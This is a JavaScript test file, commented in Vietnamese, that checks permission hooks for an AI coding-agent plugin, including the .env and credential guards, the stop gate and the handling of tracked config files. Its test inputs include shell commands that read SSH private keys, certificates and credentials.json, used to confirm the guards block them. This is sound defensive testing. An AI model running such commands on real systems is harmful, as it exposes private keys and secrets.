    const longHandoff = { 'docs/requests/2026-01-01-a/handoff.md': { text: '# Bàn giao\n' + 'x'.repeat(20000), mtime: T0 } };
    const withNote = start({ ...withAgents(stale), ...longHandoff });
    ok(withNote.length <= 9000 && withNote.startsWith(NOTE), 'rules-audit-tool AC1.4: dòng nhắc trừ vào ngân sách, tổng vẫn ≤ 9000');

    const silent = [
      ['khối khớp', withAgents(`# P\n${fresh}\n`)],
      ['khối khớp, file CRLF', withAgents(`# P\r\n${fresh.replace(/\n/g, '\r\n')}\r\n`)],
      ['AGENTS.md không có khối', withAgents('# P\n')],
      ['marker hỏng', withAgents(`${BEGIN}\nrule\n`)],
      ['không có AGENTS.md', base],
      ['thiếu baseline.json', { 'AGENTS.md': { text: stale } }],
      ['baseline.json hỏng', { 'hooks/baseline.json': { text: '{bad' }, 'AGENTS.md': { text: stale } }],
    ];
    for (const [name, files] of silent) ok(start(files) === plain, `rules-audit-tool AC1.5: ${name} → đầu ra y hệt không có kiểm baseline`);
    ok(start(withAgents(stale), { over: { isLink: () => true } }) === plain, 'rules-audit-tool AC1.5: AGENTS.md là symlink → im lặng');
    ok(start(withAgents(stale), { cfg: { bootstrapInject: false } }) === null, 'rules-audit-tool AC1.5: bootstrapInject false → không có dòng nhắc');
    ok(start(withAgents(stale), { source: 'resume' }) === null, 'rules-audit-tool AC1.5: source resume → không có dòng nhắc');

    const tplText = fs.readFileSync(path.join(CORE_DIR, 'agents', 'AGENTS.template.md'), 'utf8');
    const want = baselineDigest(extractBaselineBlock(tplText));
    ok(ss.baselineDigestOf?.(tplText) === want && ss.baselineDigestOf?.(tplText.replace(/\r?\n/g, '\r\n')) === want && ss.baselineDigestOf?.('không có marker') === null,
      'rules-audit-tool AC1.4: băm của hook trên template thật (LF và CRLF) bằng baselineDigest của managed-block');
    if (fs.existsSync(claudeDir)) {
      const built = JSON.parse(fs.readFileSync(path.join(claudeDir, 'plugins', 'core', 'hooks', 'baseline.json'), 'utf8'));
      ok(built.sha256 === want, 'rules-audit-tool AC1.3: build/claude/plugins/core/hooks/baseline.json = băm khối template hiện tại');
    }
  }
  // Công tắc allowEnvFiles: mở .env theo project, khoá/credentials vẫn bị chặn
  {
    const { pathToFileURL, CORE_DIR, os, execFileSync } = ctx;
    const dir = path.join(CORE_DIR, 'hooks', 'scripts');
    const bash = await import(pathToFileURL(path.join(dir, 'guard-bash.mjs')).href);
    const files = await import(pathToFileURL(path.join(dir, 'guard-files.mjs')).href);
    const on = () => true;
    const off = () => false;
    const sh = (command, allowEnv) => bash.decide({ tool_name: 'Bash', cwd: '.', tool_input: { command } }, { currentBranch: () => 'feature/x', reader: () => null, allowEnv });
    ok(sh('cat .env', on) === null && sh('source ./.env.local', on) === null && sh('cat .env', off)?.decision === 'ask',
      'E1: guard-bash — cờ bật thì .env cho qua, cờ tắt vẫn ask');
    ok(['cat certs/server.pem', 'cat id_rsa', 'cat credentials.json', 'cat .env && cat ~/.ssh/id_rsa'].every((c) => sh(c, on)?.decision === 'ask')
      && sh('git push origin main', on)?.decision === 'ask',
      'E1: guard-bash — cờ bật vẫn ask với khoá/credentials (kể cả đi cùng .env) và push main');
    let calls = 0;
    sh('git status && npm test', () => { calls++; return true; });
    ok(calls === 0, 'E1: guard-bash — lệnh không nhắc file bí mật thì không đọc cấu hình');
    const fd = (tool_name, tool_input, allowEnv) => files.decide({ tool_name, cwd: '/repo', tool_input }, { scopes: {}, allowEnv, ignoreCase: false });
    ok(fd('Read', { file_path: '/repo/.env' }, on) === null && fd('Write', { file_path: '/repo/.env.local' }, on) === null
      && fd('Grep', { pattern: 'x', glob: '.env*' }, on) === null && fd('Read', { file_path: '/repo/.env' }, off)?.decision === 'deny',
      'E2: guard-files — cờ bật thì Read/Write/Grep .env cho qua, cờ tắt vẫn deny');
    ok(fd('Read', { file_path: '/repo/server.key' }, on)?.decision === 'deny' && fd('Read', { file_path: '/repo/credentials.json' }, on)?.decision === 'deny'
      && fd('Grep', { pattern: 'x', glob: '*.pem' }, on)?.decision === 'deny',
      'E2: guard-files — cờ bật vẫn deny khoá/credentials');
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'aip-allowenv-'));
    try {
      const a = path.join(tmp, 'a');
      const b = path.join(tmp, 'b');
      const wt = path.join(tmp, 'wt');
      for (const r of [a, b]) execFileSync('git', ['init', '-q', r]);
      execFileSync('git', ['-C', a, '-c', 'user.email=t@t', '-c', 'user.name=t', 'commit', '-q', '--allow-empty', '-m', 'init']);
      fs.mkdirSync(path.join(a, '.claude'));
      fs.writeFileSync(path.join(a, '.claude', 'aip-gate.json'), '﻿{"allowEnvFiles": true}');
      execFileSync('git', ['-C', a, 'worktree', 'add', '-q', wt]);
      const real = (cwd, file) => files.decide({ tool_name: 'Read', cwd, tool_input: { file_path: file } }, { scopes: {} });
      ok(real(b, path.join(a, '.env')) === null && real(a, path.join(b, '.env'))?.decision === 'deny',
        'E3: guard-files — cờ đọc theo repo chứa file đích, không theo cwd');
      ok(real(wt, path.join(wt, '.env')) === null, 'E3: worktree chưa có aip-gate.json theo cờ của repo chính');
      const shReal = (cwd) => bash.decide({ tool_name: 'Bash', cwd, tool_input: { command: 'cat .env' } }, { currentBranch: () => 'feature/x' });
      ok(shReal(a) === null && shReal(b)?.decision === 'ask', 'E3: guard-bash — cờ đọc từ aip-gate.json (có BOM) của repo theo cwd');
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  }
  // Request 2026-11-11-aip-gate-config-flow: khoá nới quyền trong aip-gate.json đã bị git theo dõi bị bỏ qua.
  {
    const { pathToFileURL, CORE_DIR, os, execFileSync } = ctx;
    const dir = path.join(CORE_DIR, 'hooks', 'scripts');
    const load = (n) => import(pathToFileURL(path.join(dir, n)).href);
    const [bash, files, stop, cfgMod, ss] = await Promise.all(['guard-bash.mjs', 'guard-files.mjs', 'gate-stop.mjs', 'gate-config.mjs', 'session-start.mjs'].map(load));
    const git = (cwd, ...args) => execFileSync('git', ['-c', 'commit.gpgsign=false', '-c', 'user.email=t@t', '-c', 'user.name=t', ...args], { cwd, stdio: ['ignore', 'pipe', 'pipe'] });
    const line = (o) => JSON.stringify(o);
    const dirty = [line({ type: 'user', message: { role: 'user', content: 'sửa' } }),
      line({ type: 'assistant', message: { role: 'assistant', content: [{ type: 'tool_use', id: 't1', name: 'Edit', input: { file_path: 'a.js', old_string: 'a', new_string: 'b' } }] } })].join('\n');
    const blocked = (r) => r?.decision === 'block';
    const gateText = JSON.stringify({ allowEnvFiles: true, stopGate: false, exemptAgents: ['backend-implementer'] });
    const tmp = fs.realpathSync.native(fs.mkdtempSync(path.join(os.tmpdir(), 'aip-trust-')));
    const wt = path.join(tmp, 'wt');
    const repo = (name, { commit }) => {
      const r = path.join(tmp, name);
      fs.mkdirSync(path.join(r, '.claude'), { recursive: true });
      git(r, 'init', '-q');
      fs.writeFileSync(path.join(r, '.claude', 'aip-gate.json'), gateText);
      if (commit) git(r, 'add', '.claude/aip-gate.json');
      git(r, 'commit', '-q', '--allow-empty', '-m', 'init');
      return r;
    };
    try {
      const T = repo('tracked', { commit: true });
      const U = repo('untracked', { commit: false });
      const stopAt = (cwd, deps = {}) => stop.decide({ hook_event_name: 'Stop', stop_hook_active: false, transcript_path: 'T', cwd }, { readFile: () => dirty, env: {}, ...deps });
      const subAt = (cwd, agent_type) => stop.decide({ hook_event_name: 'SubagentStop', stop_hook_active: false, transcript_path: 'M', agent_transcript_path: 'S', agent_type, cwd },
        { readFile: () => dirty, env: {} });

      // AC3.1: allowEnvFiles
      const readEnv = (r) => files.decide({ tool_name: 'Read', cwd: r, tool_input: { file_path: path.join(r, '.env') } }, { scopes: {} });
      const catEnv = (r) => bash.decide({ tool_name: 'Bash', cwd: r, tool_input: { command: 'cat .env' } }, { currentBranch: () => 'feature/x' });
      ok(readEnv(T)?.decision === 'deny' && catEnv(T)?.decision === 'ask', 'AC3.1: allowEnvFiles trong file đã bị git theo dõi → guard .env vẫn bật');
      ok(readEnv(U) === null && catEnv(U) === null, 'AC3.1: allowEnvFiles trong file không bị theo dõi → mở .env như trước');
      ok(cfgMod.envFilesAllowed(U, { tracked: () => null }) === false && cfgMod.envFilesAllowed(U, { tracked: () => false }) === true,
        'AC3.1: allowEnvFiles khi không xác định trạng thái git → guard .env vẫn bật');

      // AC3.2: stopGate, exemptAgents
      ok(blocked(stopAt(T)) && stopAt(U) === null, 'AC3.2: stopGate:false chỉ tắt gate khi file không bị theo dõi');
      ok(blocked(stopAt(U, { tracked: () => null })), 'AC3.2: stopGate:false khi không xác định trạng thái git → gate vẫn chặn');
      ok(blocked(subAt(T, 'backend:backend-implementer')) && subAt(T, 'data:data-migration-writer') === null,
        'AC3.2: exemptAgents trong file đã bị theo dõi → về DEFAULT_EXEMPT_AGENTS (không rỗng)');
      ok(subAt(U, 'backend:backend-implementer') === null, 'AC3.2: exemptAgents trong file không bị theo dõi vẫn ghi đè danh sách mặc định');

      // AC3.3: thông điệp chặn
      const reasonT = stopAt(T)?.reason ?? '';
      ok(reasonT.includes('AIP_STOP_GATE=off') && !reasonT.includes('"stopGate": false'), 'AC3.3: file bị theo dõi → reason chỉ nêu AIP_STOP_GATE=off');
      const reasonUnknown = stopAt(U, { tracked: () => null })?.reason ?? '';
      ok(!reasonUnknown.includes('"stopGate": false'), 'AC3.3: không xác định trạng thái git → reason không gợi ý "stopGate": false');
      fs.writeFileSync(path.join(U, '.claude', 'aip-gate.json'), '{}');
      ok((stopAt(U)?.reason ?? '').includes('"stopGate": false'), 'AC3.3: file không bị theo dõi → reason giữ cả hai cách tắt');
      const N = path.join(tmp, 'nofile');
      fs.mkdirSync(N);
      git(N, 'init', '-q');
      ok((stopAt(N)?.reason ?? '').includes('"stopGate": false'), 'AC3.3: không có file cấu hình → reason giữ cả hai cách tắt');
      // gate-followups AC3.1: ngoài repo git hook không đọc aip-gate.json nên không mời đặt stopGate
      const OUT = path.join(tmp, 'outside-stop');
      fs.mkdirSync(OUT);
      const reasonOut = stopAt(OUT)?.reason ?? '';
      ok(reasonOut.includes('AIP_STOP_GATE=off') && !reasonOut.includes('"stopGate": false'), 'gate-followups AC3.1: ngoài repo git → reason chỉ nêu AIP_STOP_GATE=off');

      // AC2.1/AC3.2: testCommands nới quyền (mẫu "." biến mọi lệnh thành lệnh test) nên chỉ nhận từ file không bị theo dõi
      const withEcho = dirty + '\n' + line({ type: 'assistant', message: { role: 'assistant', content: [{ type: 'tool_use', id: 't2', name: 'Bash', input: { command: 'echo hi' } }] } });
      const echoAt = (cwd) => stop.decide({ hook_event_name: 'Stop', stop_hook_active: false, transcript_path: 'T', cwd }, { readFile: () => withEcho, env: {} });
      const TC = path.join(tmp, 'tc-tracked');
      fs.mkdirSync(path.join(TC, '.claude'), { recursive: true });
      git(TC, 'init', '-q');
      fs.writeFileSync(path.join(TC, '.claude', 'aip-gate.json'), JSON.stringify({ testCommands: ['.'] }));
      git(TC, 'add', '.claude/aip-gate.json');
      git(TC, 'commit', '-q', '-m', 'gate');
      fs.writeFileSync(path.join(U, '.claude', 'aip-gate.json'), JSON.stringify({ testCommands: ['.'] }));
      ok(blocked(echoAt(TC)) && echoAt(U) === null, 'AC2.1: testCommands trong file đã bị theo dõi bị bỏ qua; file không bị theo dõi vẫn nhận mẫu thêm');

      // AC3.4: file worktree hỏng che file repo chính, hook im lặng và không coi stopGate của repo chính
      fs.writeFileSync(path.join(U, '.claude', 'aip-gate.json'), JSON.stringify({ stopGate: false }));
      git(U, 'worktree', 'add', '-q', wt, '-b', 'wt-b');
      fs.mkdirSync(path.join(wt, '.claude'), { recursive: true });
      fs.writeFileSync(path.join(wt, '.claude', 'aip-gate.json'), '{ hỏng');
      ok(stopAt(U) === null && blocked(stopAt(wt)), 'AC3.4: file worktree hỏng → hook coi cấu hình là none, không rơi về stopGate của repo chính');

      // AC3.5: session-start bỏ handoff đã bị theo dõi; git lỗi (ngoài repo) coi là chưa theo dõi
      const writeHandoff = (r) => {
        const f = path.join(r, 'docs', 'requests', '2026-01-01-a', 'handoff.md');
        fs.mkdirSync(path.dirname(f), { recursive: true });
        fs.writeFileSync(f, '# Bàn giao\nNhánh: feature/x. Việc đang làm: hoàn thiện hook SessionStart, còn lại bước đăng ký event và test. HANDOFF\n');
        return f;
      };
      const startAt = (cwd) => ss.decide({ hook_event_name: 'SessionStart', source: 'startup', cwd }, { loadConfig: () => ({ bootstrapInject: false, ledgerInject: false }), gitRoots: () => null, loadGate: () => null })?.additionalContext ?? '';
      writeHandoff(T);
      git(T, 'add', 'docs');
      git(T, 'commit', '-q', '-m', 'handoff');
      writeHandoff(N);
      const O = path.join(tmp, 'outside');
      writeHandoff(O);
      ok(!startAt(T).includes('HANDOFF'), 'AC3.5: handoff đã bị git theo dõi → không nạp');
      ok(startAt(N).includes('HANDOFF') && startAt(O).includes('HANDOFF'), 'AC3.5: handoff chưa theo dõi hoặc ngoài repo git → nạp');
      // gate-followups AC2.2: git thật, tập ls-files một lần; file đã commit bị bỏ, file chưa theo dõi ở nguồn sau vẫn nạp
      fs.writeFileSync(path.join(T, '.claude', 'handoff.md'), '# Bàn giao\nNhánh: feature/y. Việc đang làm: hoàn thiện hook SessionStart, còn lại bước đăng ký event và test. UNTRACKED\n');
      const inT = startAt(T);
      ok(inT.includes('UNTRACKED') && !inT.includes('HANDOFF'), 'gate-followups AC2.2: handoff đã commit bị bỏ, handoff chưa theo dõi được nạp');
      if (process.platform === 'win32') {
        // FS không phân biệt hoa thường: file commit dưới tên HANDOFF.md vẫn là file ứng viên handoff.md
        const C = path.join(tmp, 'icase');
        fs.mkdirSync(path.join(C, 'docs', 'requests', 'a'), { recursive: true });
        git(C, 'init', '-q');
        fs.writeFileSync(path.join(C, 'docs', 'requests', 'a', 'HANDOFF.md'), '# Bàn giao\nNhánh: feature/x. Việc đang làm: hoàn thiện hook SessionStart, còn lại bước đăng ký event và test. ICASE\n');
        git(C, 'add', 'docs');
        git(C, 'commit', '-q', '-m', 'handoff');
        ok(!startAt(C).includes('ICASE'), 'gate-followups AC2.2: handoff đã commit khác hoa/thường không được nạp');
      }
    } finally {
      try { git(path.join(tmp, 'untracked'), 'worktree', 'remove', '--force', wt); } catch { /* bỏ qua */ }
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  }
}
